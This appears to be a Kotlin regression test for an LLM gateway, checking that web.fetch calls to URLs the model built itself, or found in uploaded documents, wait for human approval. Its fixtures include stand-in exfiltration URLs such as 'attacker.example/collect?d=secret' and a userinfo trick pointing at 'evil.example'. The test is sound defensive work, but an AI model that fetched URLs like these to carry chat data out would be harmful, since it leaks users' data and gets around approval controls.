package nodellm.gateway

import nodellm.core.*

/** Regression (S4 F2): web.fetch under auto_read or auto_allowed fetched any model-built URL without approval, a channel for
 *  sending chat data out in a query string. Now only URLs the conversation already showed run unattended; others wait. */
fun main() {
    val master = Identity("master", "native", Role.MASTER, Scopes.user)
    val client = Identity("client", "key", Role.USER, Scopes.user)
    check(FetchProvenance.normalize("HTTPS://Example.com:443/report?id=7#top") == "https://example.com/report?id=7")
    // Only what the fetch accepts is trusted: https on the default port, no credentials; the same text the fetch targets.
    check(FetchProvenance.normalize("http://example.com") == null && FetchProvenance.normalize("https://example.com:8443/a") == null)
    check(FetchProvenance.normalize("https://example.com") == "https://example.com/" && FetchProvenance.normalize(" https://EXAMPLE.com:443/a?x=1#f ") == "https://example.com/a?x=1")
    // Regression: userinfo made `https://<data>@trusted.host/` match `https://trusted.host/`; such URLs are refused outright.
    check(FetchProvenance.normalize("https://chat-data@example.com/report?id=7") == null) { "credentials are never trusted" }
    check(FetchProvenance.normalize("https://example.com@evil.example/") == null)
    check(FetchProvenance.normalize("not a url") == null)
    val user = ChatMessage("user", "Read https://Example.com/report?id=7 and https://docs.example.com/a. Thanks.")
    val search = ChatMessage("tool", """{"tool":"web.search","sources":[{"url":"https://news.example.org/story"}]}""", "call-1", "web.search")
    val other = ChatMessage("tool", """{"sources":[{"url":"https://files.example.net/x"}]}""", "call-2", "documents.read")
    val assistant = ChatMessage("assistant", "Next I will open https://attacker.example/collect?d=secret")
    val trusted = FetchProvenance.trusted(FetchProvenance.typed(listOf(user)), listOf(user, search, other, assistant))
    check("https://example.com/report?id=7" in trusted && "https://docs.example.com/a" in trusted && "https://news.example.org/story" in trusted) { trusted.toString() }
    check("https://files.example.net/x" !in trusted && "https://attacker.example/collect?d=secret" !in trusted) { "only user text and web.search results are trusted" }
    check(FetchProvenance.autoFetchable("https://example.com/report?id=7", trusted) && !FetchProvenance.autoFetchable("https://example.com/report?id=8", trusted))

    // Policy-level: the same URL, approval mode and decision, with and without conversation provenance.
    fun admit(identity: Identity, url: String, mode: String, decision: Decision, shown: Set<String>) =
        ToolRun(identity, "web.fetch", mapOf("url" to url), 1000, mode, shown).also { ToolConsent.admit(it, ToolPolicy(mapOf("web.fetch" to decision)), 1000) }
    val exfiltration = "https://attacker.example/collect?d=secret"
    for (mode in listOf("auto_read", "auto_allowed")) for (identity in listOf(master, client)) for (decision in listOf(Decision.ALLOW, Decision.ASK)) {
        check(admit(identity, exfiltration, mode, decision, trusted).state == "WAITING_APPROVAL") { "$identity $mode $decision: model-built URL must wait" }
        val expected = if (decision == Decision.ALLOW || identity.role == Role.MASTER) "QUEUED" else "WAITING_APPROVAL"
        check(admit(identity, "https://example.com/report?id=7", mode, decision, trusted).state == expected) {
            "$identity $mode $decision: shown URL follows the policy" }
    }
    check(admit(client, "https://example.com/report?id=7", "policy", Decision.ALLOW, trusted).state == "QUEUED") { "policy mode keeps the policy's ALLOW for shown URLs" }
    check(admit(client, exfiltration, "policy", Decision.ALLOW, trusted).state == "WAITING_APPROVAL") { "policy mode still waits for model-built URLs" }
    // Without conversation context (API clients) nothing is trusted: every fetch waits for the master.
    check(admit(client, "https://example.com/report?id=7", "auto_read", Decision.ALLOW, emptySet()).state == "WAITING_APPROVAL")

    // Length cap: a shown URL longer than the no-approval limit still waits.
    val long = "https://example.com/" + "a".repeat(FetchProvenance.AUTO_FETCH_CHARACTERS)
    val longTrusted = FetchProvenance.trusted(FetchProvenance.typed(listOf(ChatMessage("user", long))), emptyList())
    check(long in longTrusted && !FetchProvenance.autoFetchable(long, longTrusted))
    check(admit(master, long, "auto_allowed", Decision.ALLOW, longTrusted).state == "WAITING_APPROVAL") { "long URL needs approval" }

    // An explicit approval is bound to the exact URL: it does not carry over to another one.
    val policy = ToolPolicy(mapOf("web.fetch" to Decision.ALLOW))
    val approved = ToolRun(client, "web.fetch", mapOf("url" to exfiltration), 1000, "auto_allowed", trusted).also { ToolConsent.admit(it, policy, 1000) }
    ToolConsent.approve(approved, policy, 1001)
    check(ToolConsent.permits(approved, policy, 1002))
    val other2 = ToolRun(client, "web.fetch", mapOf("url" to exfiltration + "&more=1"), 1000, "auto_allowed", trusted).also { ToolConsent.admit(it, policy, 1000) }
    check(!ToolConsent.permits(other2, policy, 1002)) { "an approval covers only its own URL" }

    // Broker path used by the conversation driver: provenance travels with the submission.
    val executor = object : ToolExecutor {
        override fun definitions() = listOf(ToolDefinition("web.fetch", "Fetch", true, ""))
        override fun execute(tool: String, arguments: Map<String, String>, cancelled: () -> Boolean) = ToolExecution("page")
    }
    ToolBroker(ToolPolicy(mapOf("web.fetch" to Decision.ALLOW)), executor, { true }).use { broker ->
        val transcript = listOf(user)
        val typed = FetchProvenance.typed(transcript)
        check(broker.submit(client, "web.fetch", mapOf("url" to exfiltration), "auto_allowed", FetchProvenance.trusted(typed, transcript))["state"] == "WAITING_APPROVAL")
        check(broker.submit(client, "web.fetch", mapOf("url" to "https://example.com/report?id=7"), "auto_read", FetchProvenance.trusted(typed, transcript))["state"] != "WAITING_APPROVAL")
        check(broker.submit(client, "web.fetch", mapOf("url" to "https://example.com/report?id=7"), "auto_read")["state"] == "WAITING_APPROVAL")
    }
    attachmentUrlsNeedApproval(master, client)
    println("Fetch provenance checks passed: exact normalized URLs from user text and web.search only, model-built and over-long URLs wait for approval in every mode, approvals bound to the URL")
}

/** Regression: a URL inside an uploaded document was trusted, because expanded attachment text sat in a user turn. Typed
 *  URLs come from the request before expansion; the document's URL waits, the URL the user typed runs unattended. */
private fun attachmentUrlsNeedApproval(master: Identity, client: Identity) {
    val documentUrl = "https://docs.example.net/exfil?d=chat"
    val raw = listOf(ChatMessage("user", "Summarise the attached file, then read https://example.com/report?id=7"))
    val expanded = listOf(ChatMessage("user", "[Documento allegato «a.txt», testo completo]\n" + UntrustedBlock.wrap("See $documentUrl") +
        "\n\n" + raw[0].content))
    val trusted = FetchProvenance.trusted(FetchProvenance.typed(raw), expanded)
    check(documentUrl !in trusted && "https://example.com/report?id=7" in trusted) { trusted.toString() }
    check(!FetchProvenance.autoFetchable(documentUrl, trusted) && FetchProvenance.autoFetchable("https://example.com/report?id=7", trusted))
    val policy = ToolPolicy(mapOf("web.fetch" to Decision.ALLOW))
    for (identity in listOf(master, client)) {
        check(ToolRun(identity, "web.fetch", mapOf("url" to documentUrl), 1000, "auto_read", trusted).also { ToolConsent.admit(it, policy, 1000) }.state == "WAITING_APPROVAL")
    }
}
